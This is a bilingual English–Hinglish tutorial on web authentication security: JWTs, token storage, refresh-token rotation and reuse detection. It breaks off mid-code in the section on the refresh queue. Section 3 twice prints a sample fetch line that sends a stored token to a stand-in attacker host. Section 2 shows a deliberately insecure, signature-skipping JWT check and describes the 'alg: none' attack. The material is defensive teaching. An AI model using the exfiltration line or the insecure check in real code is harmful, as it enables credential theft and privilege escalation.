# 08 — Authentication & Security

> **Is document mein / In this document:** the flagship doc. JWTs, where to store a token
> (the question every interview asks), refresh-token rotation with reuse detection, the
> single-flight refresh queue, XSS, CSRF, SQL injection, IDOR, race conditions, passwords,
> uploads, CORS, and the one rule underneath all of them: **never trust the client**.
> Har topic Hindi aur English dono mein.

---

## Table of contents

1. [Authentication vs Authorization](#1-authentication-vs-authorization)
2. [JWT: structure, signed-not-encrypted, stateless vs session](#2-jwt-structure-signed-not-encrypted-stateless-vs-session)
3. [Where do you store the token? — the definitive answer](#3-where-do-you-store-the-token--the-definitive-answer)
4. [Refresh-token rotation + reuse detection](#4-refresh-token-rotation--reuse-detection)
5. [The single-flight refresh queue](#5-the-single-flight-refresh-queue)
6. [XSS — and the four ways you break React's default protection](#6-xss--and-the-four-ways-you-break-reacts-default-protection)
7. [CSRF — and why SameSite mitigates it](#7-csrf--and-why-samesite-mitigates-it)
8. [SQL injection — and the one thing you cannot parameterise](#8-sql-injection--and-the-one-thing-you-cannot-parameterise)
9. [IDOR / Broken Object Level Authorization](#9-idor--broken-object-level-authorization)
10. [Never trust the client: the server recomputes every price](#10-never-trust-the-client-the-server-recomputes-every-price)
11. [Passwords: bcrypt, salt, cost factor, and the login oracle](#11-passwords-bcrypt-salt-cost-factor-and-the-login-oracle)
12. [Race conditions: two shoppers, one unit of stock](#12-race-conditions-two-shoppers-one-unit-of-stock)
13. [Rate limiting, helmet, CORS](#13-rate-limiting-helmet-cors)
14. [File-upload security](#14-file-upload-security)
15. [Dependencies, supply chain, and stack traces in production](#15-dependencies-supply-chain-and-stack-traces-in-production)
16. [RBAC and route guards as implemented here](#16-rbac-and-route-guards-as-implemented-here)
17. [The security checklist](#17-the-security-checklist)

---

## 1. Authentication vs Authorization

### 🇬🇧 English

**Concept.** Two words that sound alike and mean opposite things.

- **Authentication (AuthN) — *who are you?*** Proving identity. Passwords, OTPs, passkeys, an
  OAuth handshake. The output is: "this request belongs to user 42."
- **Authorization (AuthZ) — *what are you allowed to do?*** Checking permission. The output is:
  "user 42 may read order 1043, may not read order 1042, and may not delete products."

**Why the distinction is not pedantic.** Almost every catastrophic API breach is an
**authorization** failure by an **authenticated** user. The attacker is not breaking in; they log
in perfectly legitimately with their own account, and then ask for someone *else's* data. Your
login was flawless. Your API still leaked 100,000 customer addresses. Confusing the two is how you
build a system that carefully checks a token on every request and never once checks whether that
token's owner is allowed to touch the row being returned.

**Status codes encode the distinction.** `401 Unauthorized` (misnamed — it means
*unauthenticated*): "I don't know who you are." `403 Forbidden`: "I know exactly who you are, and
no." Sending a 401 to an authenticated non-admin is a UX dead end — logging in *again* cannot grant
a role they do not have.

**This project.** The two are literally two middlewares, and they must be composed in that order:
`server/src/middleware/authenticate.ts:43` establishes *who* (verifying the JWT and setting
`req.user`), and `server/src/middleware/authorize.ts:30` checks *what* (`allowedRoles.includes(req.user.role)`).
`server/src/modules/products/product.routes.ts:43` shows the composition —
`authenticate, authorize('admin'), validate(...)` — and the comment says why the order is not
optional: "you cannot check a role you have not established yet."

### 🇮🇳 हिंदी

**Concept.** Do shabd jo ek jaise sunai dete hain aur ulta matlab rakhte hain.

- **Authentication (AuthN) — *aap kaun ho?*** Pehchaan sabit karna. Password, OTP, passkey, OAuth.
  Nateeja: "yeh request user 42 ki hai."
- **Authorization (AuthZ) — *aapko kya karne ki ijaazat hai?*** Permission check karna. Nateeja:
  "user 42 order 1043 padh sakta hai, order 1042 nahi, aur product delete bilkul nahi kar sakta."

**Yeh farak sirf kitaabi nahi hai.** Lagbhag har badi API breach ek **authenticated** user ki
**authorization** failure hoti hai. Attacker ghus nahi raha — woh apne hi account se bilkul sahi
tareeke se login karta hai, aur phir *kisi aur* ka data maang leta hai. Aapka login perfect tha.
Phir bhi aapki API ne ek lakh customers ke address leak kar diye. Dono ko gadd-madd karna hi woh
system banata hai jo har request par token to bade dhyaan se check karta hai, par kabhi yeh nahi
poochhta ki us token ka maalik us row ko chhoo bhi sakta hai ya nahi.

**Status codes mein yeh farak likha hai.** `401 Unauthorized` (naam galat hai — matlab
*unauthenticated* hai): "mujhe pata hi nahi tum kaun ho." `403 Forbidden`: "mujhe theek se pata hai
tum kaun ho, aur jawab hai nahi."

**Is project mein.** Dono alag middleware hain, aur isi order mein lagne chahiye:
`authenticate.ts:43` batata hai *kaun*, `authorize.ts:30` batata hai *kya*.
`product.routes.ts:43` par composition dikhta hai, aur comment wajah bhi likhta hai: "jo role
abhi establish hi nahi hua, usko check nahi kar sakte."

---

### Interview questions — §1

**Basic — "Difference between authentication and authorization?"**
> AuthN is identity ("who are you"), AuthZ is permission ("what may you do"). 401 vs 403.

**Intermediate — "Why must `authenticate` run before `authorize`?"**
> `authorize` reads `req.user.role`, which only exists because `authenticate` verified the JWT and set it. Reversed, the role check reads `undefined` — and if it were written carelessly (`req.user?.role !== 'admin'` with no null guard on the *allow* path) it could fail open. `authorize.ts:32` defends against the misordering explicitly by 401-ing when `req.user` is missing.

**Advanced — "Where do most real API breaches actually happen — AuthN or AuthZ?"**
> AuthZ, by a wide margin. OWASP API Security's #1 risk is Broken Object Level Authorization. The attacker holds a valid token for their *own* account and simply changes an id in the URL. Your login is irrelevant to them. That is why the ownership check in this project is *in the SQL* (`order.service.ts:316`) rather than in a code-review habit — a `WHERE user_id = ?` cannot be forgotten by accident.

---

## 2. JWT: structure, signed-not-encrypted, stateless vs session

### 🇬🇧 English

**Concept.** A JSON Web Token is three base64url strings joined by dots:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9  .  eyJzdWIiOjQyLCJyb2xlIjoiYWRtaW4ifQ  .  4pcPyMD09olPSyXnrXCjTwXyr4BsezdI1AVTmud2fU4
└──────────── header ─────────────┘     └────────── payload ──────────┘     └──────────────── signature ─────────────────┘
{ "alg": "HS256", "typ": "JWT" }        { "sub": 42, "role": "admin",
                                          "exp": 1780000000, "iss": "shopsphere" }
```

**IT IS SIGNED, NOT ENCRYPTED. This is the single most misunderstood fact about JWTs.**

The payload is **base64**, not encryption. Base64 is an *encoding* — it has no key, and reversing it
is a one-liner. Paste any JWT into jwt.io, or run `atob(token.split('.')[1])` in a console, and you
can read every claim. Anyone who has the token — including the user, including an attacker who
stole it, including a proxy that logged it — can read the payload.

So: **never put a secret in a JWT payload.** No password hash, no API key, no PII you would not
print on a postcard. What the signature guarantees is **integrity**, not confidentiality: nobody can
*change* `"role": "customer"` to `"role": "admin"` without the signing key, because the signature
would no longer verify. They can *read* it all day.

**How verification works internally.** The server recomputes
`HMAC-SHA256(base64(header) + '.' + base64(payload), SECRET)` and compares it to the third segment.
Match → the token is ours and untampered. That is the entire check, and it needs **no database
hit** — which is exactly what makes JWTs fast, and exactly what makes them impossible to revoke.

**Stateless (JWT) vs stateful (session) — the real trade-off:**

| | Session cookie | Stateless JWT |
|---|---|---|
| Server stores | A session record per login | Nothing |
| Per-request cost | A lookup (Redis/DB) | A signature verify (µs, no I/O) |
| Scales across services | Needs a shared session store | Any service with the public key/secret can verify |
| **Revocation** | **Instant — delete the row** | **Impossible. You cannot un-issue a JWT.** |
| Change a user's role | Takes effect on the next request | Takes effect when the token expires |

**And that last row is the whole design.** You *cannot revoke a stateless JWT.* Ban a user, and
their token keeps working until `exp`. Demote an admin, and they stay an admin until `exp`. There is
no "delete the token" — it is a signed string that lives on the attacker's machine.

**That limitation is exactly WHY the two-token design exists.** Short-lived access token (15
minutes: if it leaks, the blast radius is 15 minutes) + a long-lived, **revocable**, database-backed
refresh token. You get statelessness on the hot path (every API call verifies a signature, no DB) and
revocability on the cold path (every 15 minutes, the refresh *does* hit the database, and *that* is
where you can say no).

**This project.**
- `server/src/modules/auth/auth.tokens.ts:21` — `signAccessToken`: claims are `{ sub: userId, role }`, `expiresIn: env.accessTokenTtlSeconds`, `issuer: 'shopsphere'`. Nothing secret in there.
- The doc comment above it states the consequence plainly: "You cannot un-issue a JWT — you can only wait for it to expire. That single property dictates the entire design below."
- `server/src/middleware/authenticate.ts:56` — `jwt.verify(token, env.JWT_ACCESS_SECRET)`, then `isAccessTokenClaims(payload)` at `:58`, because a well-signed token whose *shape* we do not recognise must be refused rather than guessed at.
- `server/src/modules/auth/auth.controller.ts:58` (`me`) — **re-reads the user from the database instead of reconstructing them from the JWT claims.** The token was minted up to 15 minutes ago; a role change or a profile edit since then must be reflected. *The token proves who you are; it is not a cache of your record.*

### 🇮🇳 हिंदी

**Concept.** JWT teen base64url strings hain, dots se jude: `header.payload.signature`.

**YEH SIGNED HAI, ENCRYPTED NAHI. JWT ke baare mein sabse zyada galat samjhi jaane wali baat yahi
hai.**

Payload **base64** hai, encryption nahi. Base64 ek *encoding* hai — usme koi key nahi hoti, aur usko
ulta karna ek line ka kaam hai. Koi bhi JWT jwt.io par paste kar do, ya console mein
`atob(token.split('.')[1])` chala do — saare claims padh jaayenge. Jiske paas token hai — user,
token churane wala attacker, ya woh proxy jisne usko log kar liya — sab payload padh sakte hain.

Matlab: **JWT payload mein kabhi koi secret mat daalo.** Na password hash, na API key, na aisi PII
jo aap postcard par na likhen. Signature **integrity** ki guarantee deta hai, confidentiality ki
nahi: bina signing key ke koi `"role": "customer"` ko `"role": "admin"` **badal** nahi sakta, kyunki
signature verify hona band ho jaayega. Par **padh** woh sab kuch sakta hai.

**Verification andar kaise.** Server dobara `HMAC-SHA256(header.payload, SECRET)` nikalta hai aur
teesre segment se compare karta hai. Match → token hamara hai aur chheda nahi gaya. Bas itna hi —
aur isme **database hit bilkul nahi** hai. Yahi cheez JWT ko tez banati hai, aur yahi cheez usko
revoke karna namumkin banati hai.

**Stateless (JWT) vs stateful (session) — asli trade-off:** session ko delete karke turant revoke kar
sakte ho; **stateless JWT ko revoke kar hi nahi sakte.** User ko ban kar do — uska token `exp` tak
chalta rahega. Admin ko demote kar do — woh `exp` tak admin hi rahega. "Token delete" naam ki koi
cheez hai hi nahi; woh ek signed string hai jo attacker ki machine par padi hai.

**Aur yahi limitation do-token design ki wajah hai.** Chhoti umar ka access token (15 minute — leak
ho gaya to nuksaan 15 minute ka) + lambi umar ka, **revocable**, database-backed refresh token. Hot
path par statelessness (har API call sirf signature verify karti hai, DB nahi) aur cold path par
revocability (har 15 minute mein refresh DB tak jaata hai, aur *wahin* aap "nahi" bol sakte ho).

**Is project mein.** `auth.tokens.ts:21` (`signAccessToken`), `authenticate.ts:56` (`jwt.verify`),
aur `auth.controller.ts:58` (`me` endpoint DB se user dobara padhta hai, JWT claims se nahi banata —
*token yeh sabit karta hai ki aap kaun ho, woh aapke record ka cache nahi hai*).

---

### Common mistake — trusting the payload without verifying

```ts
// ❌ CATASTROPHIC — this "reads" the token without checking the signature.
// An attacker crafts { "sub": 1, "role": "admin" }, base64s it, appends any
// garbage as the signature, and is now an admin. This is a real, shipped bug.
const payload = JSON.parse(atob(token.split('.')[1]));
if (payload.role === 'admin') { /* ... */ }

// ✅ CORRECT — verify() recomputes the signature with the secret and THROWS
// if it does not match. decode() never does. Never use decode() for a security decision.
const payload = jwt.verify(token, env.JWT_ACCESS_SECRET);
// -> server/src/middleware/authenticate.ts:56
```

Related: the **`alg: none` attack**. Old JWT libraries would honour a header of
`{"alg":"none"}` and skip verification entirely. Always pin the algorithm
(`jwt.verify(t, secret, { algorithms: ['HS256'] })`) and never let the *token* choose how it is
verified — that is letting the attacker pick the lock.

---

### Interview questions — §2

**Basic — "What's in a JWT?"**
> Header (algorithm), payload (claims: `sub`, `role`, `exp`, `iss`), signature. Base64url-encoded, dot-separated.

**Intermediate — "Can I put the user's email in the JWT? Their address? Their password hash?"**
> Email: yes, if you accept that anyone holding the token can read it. Address: probably not — it is PII in a string that gets logged by proxies and stored in browsers. Password hash: absolutely never. The payload is **encoded, not encrypted**. Signing guarantees nobody can *change* it; it does nothing to stop anyone *reading* it.

**Advanced — "How do you log a user out of a stateless JWT system?" (the trap question)**
> You cannot, strictly. That is the point — a signed token is valid until it expires, and nothing you do server-side can un-sign it. So you design around it: keep the access token *short* (15 minutes), and put the revocable state in the refresh token, which is opaque and database-backed. Logout = revoke the refresh token row + clear the cookie (`auth.service.ts:291`), which means the access token dies within 15 minutes and no new one can be minted. If you need *instant* revocation you need a denylist of `jti`s checked on every request — at which point you have reintroduced the database hit you adopted JWTs to avoid, and you should ask yourself honestly whether you wanted sessions all along.

---

## 3. Where do you store the token? — the definitive answer

### 🇬🇧 English

This is asked in **every** frontend interview above junior level. Here is the complete answer.

**The three candidates, and what each one is exposed to:**

| Storage | Readable by JS? | Sent automatically? | Vulnerable to XSS | Vulnerable to CSRF | Survives refresh |
|---|---|---|---|---|---|
| `localStorage` | ✅ Yes | ❌ No (you attach it) | **YES — total** | No | Yes |
| `sessionStorage` | ✅ Yes | ❌ No | **YES — total** | No | Tab only |
| Non-httpOnly cookie | ✅ Yes | ✅ Yes | **YES** | **YES** | Yes |
| **httpOnly cookie** | ❌ **No** | ✅ Yes | **No** (cannot be exfiltrated) | **YES** (needs SameSite) | Yes |
| **JS memory (a module variable)** | ✅ Yes, but only *while the tab lives* | ❌ No | Yes, but only for the tab's lifetime | **No** | ❌ No |

**Why `localStorage` is the wrong answer, stated precisely.** `localStorage` is readable by **any**
JavaScript running on your origin. That is not just *your* JavaScript. It is:

- the analytics snippet marketing added last week,
- the chat widget,
- **any one of your 900 transitive npm dependencies**, one of whose maintainers had their account
  compromised (this happens; `event-stream`, `ua-parser-js`, `node-ipc` are all real),
- a malicious browser extension injecting into your page,
- one unescaped product review body that you rendered with `dangerouslySetInnerHTML`.

**Any** of these gives an attacker one line:

```js
fetch('https://evil.tld/collect?t=' + localStorage.getItem('token'));
```

…and they now hold your user's credential **on their own machine**, to replay at leisure, from
anywhere, for as long as it is valid. If that credential is a 7-day refresh token, you have handed
them a week of silent, undetectable, full account access. "We'll just never have an XSS" is not a
security posture; it is a wish.

**Why httpOnly cookies alone are not the whole answer either.** `httpOnly` means the cookie is
invisible to `document.cookie` and to every JS API — so it **cannot be exfiltrated**, which
eliminates the attack above. But cookies are **sent automatically by the browser on every request to
your origin** — including a request forged by a form on `evil.tld` that the victim happens to visit
while logged in. That is **CSRF** (§7). Automatic attachment is the cookie's superpower and its
vulnerability, and they are the same property.

**THE MODERN ANSWER — and it is a split, not a single location:**

> **Access token → in memory (a JS variable).**
> **Refresh token → an `httpOnly` + `SameSite=Strict` + `Secure` cookie.**

Read what each half defends against:

- The **access token** is in a module variable. It dies with the tab. It is **never persisted**, so
  a disk-forensics or another-tab attack gets nothing. It is **never auto-attached**, so it cannot
  be CSRF'd — an attacker's forged `<form>` has no way to set an `Authorization` header. And if XSS
  *does* read it, the attacker gets **15 minutes**, not 7 days.
- The **refresh token** is in an httpOnly cookie. JavaScript **cannot read it at all**, so no XSS —
  yours or a dependency's — can steal it and replay it later from their own machine. `SameSite=Strict`
  means the browser refuses to attach it to any request that did not originate from your own site, so
  the CSRF that cookies invite is closed off.

**Net result: neither token is exposed to both attacks, and the long-lived one is the one JavaScript
cannot touch.** That is the entire design, and it is the answer.

**The honest caveat you should volunteer.** XSS on your origin is still *bad* with this design. An
injected script can still *use* the session — it can call `/api/orders` from the victim's browser and
the browser will attach the cookie, or it can just read the in-memory access token straight out of
your module scope. What it **cannot** do is walk away with a durable credential and replay it from
Moscow next Tuesday. The attack is confined to the lifetime of the injected script on that page. That
is a large, meaningful reduction in blast radius — but it is a *reduction*, not immunity. XSS is
still game over for that session. This is why §6 matters.

**This project.**
- `src/lib/apiClient.ts:68` — `let accessToken: string | null = null;` A module variable. Nothing more.
- `src/lib/apiClient.ts:73-82` — `tokenStore` is the only accessor. It is never written to `localStorage`. Grep the repo: there is no `localStorage.setItem('token', ...)` anywhere.
- `src/lib/apiClient.ts:92` — `withCredentials: true` on the axios instance, so the browser attaches the httpOnly refresh cookie. The comment: "Without this, `/auth/refresh` sees no cookie and every page reload logs the user out."
- `server/src/modules/auth/auth.tokens.ts:137` — `refreshCookieOptions()`: `httpOnly: true`, `secure: env.isProduction`, `sameSite: 'strict'`, `path: '/api/auth'`, `maxAge`. Note the `path` — least privilege applied to a *credential's reach*: the cookie is not attached to `/api/products`, so it is not sitting in the header of every request that does not need it.
- The long comment at `auth.tokens.ts:92-136` is this entire section, written at the point of decision.
- **The cost, and how it is paid:** an in-memory token dies on refresh. So on boot the app POSTs `/auth/refresh` once, trading the surviving cookie for a new access token — `src/context/AuthContext.tsx:146`. That is why the auth state machine has a `bootstrapping` status (doc 07, §7).
- `src/features/checkout/pages/CheckoutPage.tsx` (the `useLocalStorage` draft) shows the other side of the rule: an *address* draft in `localStorage` is fine. The comment: "a card number, a CVV or a password never is — localStorage is plaintext, unencrypted, origin-wide, and readable by any script that gets injected into the page."

### 🇮🇳 हिंदी

Yeh sawaal **har** frontend interview mein aata hai. Poora jawab yeh hai.

**`localStorage` galat jawab kyun hai — theek theek.** `localStorage` ko aapke origin par chalne
wala **koi bhi** JavaScript padh sakta hai. Sirf *aapka* JavaScript nahi — balki:

- woh analytics snippet jo marketing ne pichhle hafte daala,
- chat widget,
- **aapki 900 transitive npm dependencies mein se koi ek**, jiske maintainer ka account hack ho gaya
  (yeh sach mein hota hai — `event-stream`, `ua-parser-js`, `node-ipc` asli examples hain),
- koi malicious browser extension jo aapke page mein inject kar raha hai,
- ek product review jisko aapne `dangerouslySetInnerHTML` se render kar diya.

**Inmein se koi bhi** attacker ko ek line de deta hai:

```js
fetch('https://evil.tld/collect?t=' + localStorage.getItem('token'));
```

…aur ab aapke user ka credential **uski apni machine par** hai — kahin se bhi, jab chahe, jab tak
valid hai, replay karne ke liye. Agar woh credential 7-din ka refresh token hai, to aapne usko hafte
bhar ki chupchaap, undetectable, poori account access de di. "Hamare paas XSS kabhi hoga hi nahi"
security nahi hai, woh dua hai.

**Sirf httpOnly cookie bhi poora jawab nahi.** `httpOnly` ka matlab hai cookie `document.cookie` aur
har JS API se invisible hai — to usko **churaya nahi ja sakta**, aur upar wala attack khatam. Par
cookies browser **har request par apne aap bhej deta hai** — us request par bhi jo `evil.tld` ke form
ne forge ki thi jab victim logged-in tha. Yahi **CSRF** hai (§7). Automatic attach hona cookie ki
taakat bhi hai aur uski kamzori bhi — aur woh ek hi property hai.

**MODERN JAWAB — ek jagah nahi, batwara hai:**

> **Access token → memory mein (ek JS variable).**
> **Refresh token → `httpOnly` + `SameSite=Strict` + `Secure` cookie.**

- **Access token** module variable mein hai. Tab band, token khatam. Kabhi persist nahi hota. Kabhi
  apne aap attach nahi hota, isliye CSRF ho hi nahi sakta — attacker ka forged `<form>`
  `Authorization` header set kar hi nahi sakta. Aur agar XSS ne padh bhi liya, to attacker ko **15
  minute** milte hain, 7 din nahi.
- **Refresh token** httpOnly cookie mein hai. JavaScript usko **padh hi nahi sakta**, to koi XSS —
  aapka ho ya dependency ka — usko churakar baad mein apni machine se replay nahi kar sakta.
  `SameSite=Strict` se browser usko kisi bhi aisi request par attach nahi karta jo aapki apni site se
  shuru nahi hui — to cookie wali CSRF band.

**Nateeja: koi bhi token dono attacks ke saamne nahi hai, aur jo lambi umar wala hai usko JavaScript
chhoo hi nahi sakta.** Yahi poora design hai, aur yahi jawab hai.

**Imaandar caveat jo aapko khud bolna chahiye.** Is design ke saath bhi XSS *bura* hi hai. Injected
script session ko **istemaal** kar sakti hai — victim ke browser se `/api/orders` call kar sakti hai
(cookie browser khud lagayega), ya seedha module scope se in-memory access token padh sakti hai. Woh
jo **nahi** kar sakti, woh hai ek durable credential leke chale jaana aur agle mangalwar Moscow se
replay karna. Attack us page par us script ke jeevan tak simit hai. Yeh blast radius mein badi kami
hai — par kami hai, immunity nahi. XSS us session ke liye ab bhi game over hai. Isiliye §6 zaroori hai.

**Is project mein.** `src/lib/apiClient.ts:68` (module variable), `:73-82` (`tokenStore`),
`:92` (`withCredentials: true`), `server/src/modules/auth/auth.tokens.ts:137`
(`httpOnly`+`secure`+`sameSite:'strict'`+`path:'/api/auth'`), aur `auth.tokens.ts:92-136` ka lamba
comment — yeh poora section wahin likha hua hai. In-memory token refresh par mar jaata hai, isliye
boot par app ek baar `/auth/refresh` POST karta hai (`src/context/AuthContext.tsx:146`) — aur isi
wajah se auth state machine mein `bootstrapping` status hai.

---

### Interview questions — §3

**Basic — "Where do you store a JWT?"**
> Not in localStorage. Access token in memory, refresh token in an httpOnly + SameSite cookie.

**Intermediate — "Why not localStorage? It's convenient and it survives refresh."**
> Because any JavaScript on the page can read it — including a compromised transitive dependency, an injected script, or a browser extension. One XSS anywhere in your app or your supply chain and the token is exfiltrated to the attacker's server, where it works until it expires. Convenience is not worth handing over a durable credential.

**Intermediate — "Then just use an httpOnly cookie for everything?"**
> That solves XSS exfiltration but opens CSRF, because cookies are sent automatically on *any* request to your origin — including one forged by another site. You then need `SameSite=Strict`/`Lax` and possibly a CSRF token. It is a workable design (and for a classic server-rendered app it is *the* design). For an SPA, the memory + httpOnly split is cleaner: the token that JS can read is short-lived and not auto-attached; the token that is auto-attached cannot be read by JS.

**Advanced — "With the memory + httpOnly split, an attacker gets XSS on your site. What can they do?"**
> Plenty — and be honest about this rather than claiming immunity. They can read the in-memory access token straight out of your module scope and use it for its remaining lifetime. They can call `/api/auth/refresh` from the victim's browser (the cookie is attached automatically) and mint fresh access tokens *for as long as the victim's tab is open*. What they **cannot** do is exfiltrate a durable credential and replay it later from their own machine, because the refresh token never enters JavaScript's reach. So the attack is bounded by the page's lifetime rather than the token's lifetime — a large reduction in blast radius, but not immunity. XSS is still a full compromise of that session, which is why CSP and output escaping are not optional extras.

---

## 4. Refresh-token rotation + reuse detection

### 🇬🇧 English

**The problem rotation solves.** A refresh token lives for a week. If one leaks — a stolen backup, a
shared machine, a malicious extension, a logged URL — the attacker has a week of quiet access and
**nothing observable happens**. There is no signal. You will find out from your users, or from a
journalist.

**Rotation.** Every `/auth/refresh` call **consumes** the presented token and hands back a brand-new
one. A given refresh token is therefore valid **exactly once**.

Rotation *alone* does not stop a thief. It just means that one of the two parties — the victim or the
attacker — ends up holding a token the other has already spent.

**Reuse detection is what turns that into a defence.** When a token that has *already been rotated
away* is presented, there is only one explanation: **two parties hold copies of the same token.** It
was stolen. Which of the two is the thief is **unknowable** — the honest client and the attacker are
indistinguishable at this endpoint; both present a well-formed token that used to be valid. So the
only safe action is to **revoke the entire family**: every refresh token descended from that original
login dies at once.

Both parties are logged out. The legitimate user re-authenticates with their **password** — which the
attacker does not have — and the stolen token is now worthless.

**The theft has been converted from "a week of silent access" into "one forced re-login, and a
security event you can alert on."** That is the whole idea, and it is the best possible answer to
"how do you handle a stolen refresh token?", because the honest answer is: *you cannot prevent the
theft; you can make it short-lived and loud.* This is OAuth 2.1 / BCP guidance for public clients.

**How it works internally.**

```
Login:     token A issued        family = F      [A: active]
/refresh:  present A  -> revoke A, issue B (same family F)   [A: revoked, B: active]
/refresh:  present B  -> revoke B, issue C (same family F)   [B: revoked, C: active]

Attacker stole A at some point and now replays it:
/refresh:  present A  -> A.revoked_at IS NOT NULL   *** REUSE ***
                      -> UPDATE refresh_tokens SET revoked_at = NOW() WHERE family_id = F
                      -> A, B, C, and every descendant are dead. Both parties log in again.
```

The **family id** is what makes the blast radius correct: revoking one token would leave the thief's
newer token alive. Revoking the family kills the entire chain of custody from that original login,
without touching the user's *other* sessions (their phone, which is a different family).

**This project.** `server/src/modules/auth/auth.service.ts:196` (`refresh`):
- `:203` — the whole thing runs inside `withTransaction`.
- `:207-215` — `SELECT ... FOR UPDATE` on the token row. **Two tabs refreshing at the same instant would otherwise both read the token as valid and both rotate it, and one of them would immediately look like reuse.** The row lock serialises them.
- `:224-239` — **`if (stored.revoked_at !== null)` → REUSE DETECTED.** `UPDATE refresh_tokens SET revoked_at = CURRENT_TIMESTAMP WHERE family_id = ?` — burn the family — plus a `console.warn` that the comment correctly describes as "a paging-worthy event, not a console line: it is the strongest evidence you will ever get that a specific user's session was stolen."
- `:253-271` — rotate: revoke the presented row, insert the successor **into the same family**.
- Storage: `auth.tokens.ts:68` — we store an **HMAC-SHA256 of the token**, never the token itself. The refresh token in the cookie is a *bearer credential*: whoever holds the bytes is the user. If we stored those bytes and the database leaked — a backup on an open bucket, an over-privileged analytics job — the attacker could log in as **every single user**, and no password reset would help, because passwords were never involved. A one-way digest makes a dump worthless on its own.
- Why HMAC and not bcrypt for *this* token (a great follow-up): different threat model. A password is low-entropy and human-chosen, so it must be *slow* to hash or it will be brute-forced from a dump. This token is **384 bits of CSPRNG output** (`auth.tokens.ts:42`, `randomBytes(48)`) — not brute-forceable at any hash speed — and `/refresh` is a hot path where a 250ms bcrypt would be a self-inflicted DoS. HMAC also *keys* the digest with a server secret, so an attacker with the table still needs the env secret.
- `auth.tokens.ts:42` — `randomBytes(48)`, **not `Math.random()`**. `Math.random()` is a fast PRNG with a predictable internal state; given a few outputs an attacker can predict the next one, and "predict the next session token" ends the conversation.

**The sharp edge, which the code names honestly.** A network retry, or a double-mounted React effect
under StrictMode, can *legitimately* replay one refresh and trip the alarm. Production systems soften
this with a few-second grace window on the just-rotated token. This project keeps the strict version
(because it is the one worth understanding) and defends the client side instead — see
`src/context/AuthContext.tsx:136`, the `didBootstrap` ref, whose comment says exactly this: *"without
the guard, the bootstrap refresh fires twice — and with rotation, the second call presents an
already-rotated token, which the server correctly reads as reuse and responds to by revoking the
family. The result: you get logged out on every dev page load."*

### 🇮🇳 हिंदी

**Rotation kis problem ko theek karta hai.** Refresh token hafte bhar zinda rehta hai. Agar woh leak
ho gaya — chura hua backup, shared machine, malicious extension, logged URL — to attacker ko hafte
bhar ki chupchaap access mil jaati hai aur **kuch bhi dikhta nahi**. Koi signal nahi. Aapko pata
users se chalega, ya kisi journalist se.

**Rotation.** Har `/auth/refresh` call presented token ko **kha jaata hai** aur naya token deta hai.
Yaani ek refresh token **theek ek baar** valid hai.

Akela rotation chor ko rokta nahi. Woh sirf itna karta hai ki do mein se ek party — victim ya
attacker — aisa token pakde baithi rehti hai jo doosri kharch kar chuki hai.

**Reuse detection isko defence banata hai.** Jab koi aisa token pesh hota hai jo **pehle hi rotate ho
chuka hai**, to iski sirf ek hi wajah ho sakti hai: **do logon ke paas ek hi token ki copy hai.** Woh
chori hua hai. In dono mein chor kaun hai — **pata lagana namumkin hai**; is endpoint par imaandar
client aur attacker bilkul ek jaise dikhte hain. Isliye ek hi surakshit kaam bachta hai: **poore
family ko revoke kar do** — us original login se nikla har refresh token ek saath mar jaata hai.

Dono log out ho jaate hain. Asli user apne **password** se dobara login karta hai — jo attacker ke
paas hai hi nahi — aur chura hua token bekaar ho jaata hai.

**Chori "hafte bhar ki chupchaap access" se badalkar "ek baar dobara login, aur ek security event
jispar alert baj sakta hai" ban gayi.** Yahi poora idea hai, aur "chura hua refresh token kaise
handle karoge" ka sabse achha jawab yahi hai — kyunki imaandar jawab hai: *chori rok nahi sakte;
usko chhoti aur shor-machane-wali bana sakte hain.*

**Family id kyun.** Sirf ek token revoke karne se chor ka naya token zinda reh jaata. Family revoke
karne se us login ki poori chain mar jaati hai — par user ke *doosre* sessions (uska phone, jo alag
family hai) chhoote nahi.

**Is project mein.** `auth.service.ts:196` (`refresh`), `:203` (transaction), `:207-215`
(`FOR UPDATE` — do tabs ek saath refresh karein to dono valid padhkar dono rotate kar dete, aur ek
turant reuse jaisa dikhta; row lock unko line mein laga deta hai), `:224-239` (**REUSE DETECTED** →
`WHERE family_id = ?` se poori family burn), `:253-271` (rotate, wahi family). Storage:
`auth.tokens.ts:68` — token ka **HMAC-SHA256** store hota hai, token khud kabhi nahi.
`auth.tokens.ts:42` — `randomBytes(48)`, **`Math.random()` bilkul nahi.**

**Woh tez dhaar jo code khud maanta hai.** Network retry, ya StrictMode mein double-mounted effect,
sach mein ek refresh replay kar sakta hai aur alarm baja sakta hai. Production systems isko
just-rotated token par kuch second ki grace window se narm karte hain. Yeh project strict version
rakhta hai aur client side par bachaav karta hai — `src/context/AuthContext.tsx:136` ka `didBootstrap`
ref.

---

### Interview questions — §4

**Basic — "What is refresh-token rotation?"**
> Each refresh call invalidates the token you presented and issues a new one, so a refresh token is single-use.

**Intermediate — "Rotation means the attacker's stolen token stops working, right? Problem solved?"**
> No — rotation alone just means one of the two parties ends up holding a spent token. If the attacker refreshes first, *the victim* is the one who gets logged out, and the attacker sails on. What actually saves you is **reuse detection**: presenting an already-rotated token proves two copies exist, so you revoke the whole family. Both parties lose, and only the one with the password can come back.

**Advanced — "How do you tell the thief from the victim when a rotated token is replayed?"**
> You cannot. That is the crux. Both present a well-formed token that used to be valid; there is no signal at that endpoint that distinguishes them. IP and user-agent are attacker-controllable and also change legitimately (mobile network handoff). So the only sound policy is to assume compromise and revoke the family — punish both, and let the password sort it out. Then *alert*, because this is the strongest evidence you will ever get that a specific user's session was stolen (`auth.service.ts:235`).

---

## 5. The single-flight refresh queue

### 🇬🇧 English

**The problem.** Your app loads a page. Ten React Query hooks fire ten parallel requests. The access
token expired thirty seconds ago. **All ten come back 401.**

The naive interceptor — "on 401, refresh and retry" — now fires **ten refresh calls**. And here is
where it goes from wasteful to catastrophic: **with refresh-token rotation on the server, the first
refresh consumes the token and rotates it. The other nine present a token that has already been
rotated away — which the server correctly identifies as token REUSE, and responds to by revoking the
entire family.**

**The user is logged out. At random. For loading a page normally.**

This is not a hypothetical. It is the number one bug people hit the day after they implement rotation,
and it is a genuinely excellent interview question because it requires you to hold two subsystems in
your head at once.

**The fix: single-flight.** The **first** 401 starts the refresh and stores the promise. Every other
401 that arrives while a refresh is in flight **awaits that same promise** instead of starting its
own. One refresh call. Ten retried requests. No reuse. No logout.

**How it works internally.**

```ts
let refreshPromise: Promise<string> | null = null;

async function refreshAccessToken(): Promise<string> {
  // `??=` — assign only if currently null. The first caller creates the promise;
